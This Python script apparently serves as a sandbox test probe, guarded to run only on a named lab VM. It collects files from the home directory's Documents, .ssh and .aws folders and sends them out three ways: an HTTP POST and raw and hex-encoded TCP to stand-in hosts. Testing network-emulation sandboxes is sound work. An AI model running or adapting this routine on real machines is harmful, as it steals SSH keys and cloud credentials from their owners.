"""Fakenet probe (benign): the exfiltration shape. Reads the planted decoy documents and credentials, then ships them three ways:
an HTTP POST to an emulated web server, raw bytes to an unlisted port, and hex-encoded to another. Every channel carries the decoys'
canary tokens, so the peer must report them (plain, plain, hex)."""
import socket as _s, sys as _sys
if _s.gethostname() != "hermes-tier2-guest":          # lab-only probe: it reads or contacts things, so it never runs anywhere else
    _sys.exit("lab-only probe: refusing to run outside the Tier 2 sample VM")
import binascii, os, socket, urllib.request

home = os.path.expanduser("~")
blob = b""
for root in (os.path.join(home, "Documents"), os.path.join(home, ".ssh"), os.path.join(home, ".aws")):
    for dirpath, _, names in os.walk(root):
        for n in sorted(names):
            try:
                with open(os.path.join(dirpath, n), "rb") as f:
                    blob += f.read(4096)
            except OSError:
                pass
print(f"LEDGER collected {len(blob)} bytes", flush=True)

req = urllib.request.Request("http://203.0.113.60/upload", data=blob, method="POST")
print("LEDGER http_post", urllib.request.urlopen(req, timeout=8).status, flush=True)
s = socket.create_connection(("203.0.113.61", 9101), timeout=5)
s.sendall(blob)
s.close()
print("LEDGER raw_tcp sent", flush=True)
s = socket.create_connection(("203.0.113.62", 9102), timeout=5)
s.sendall(binascii.hexlify(blob))
s.close()
print("LEDGER hex_tcp sent", flush=True)
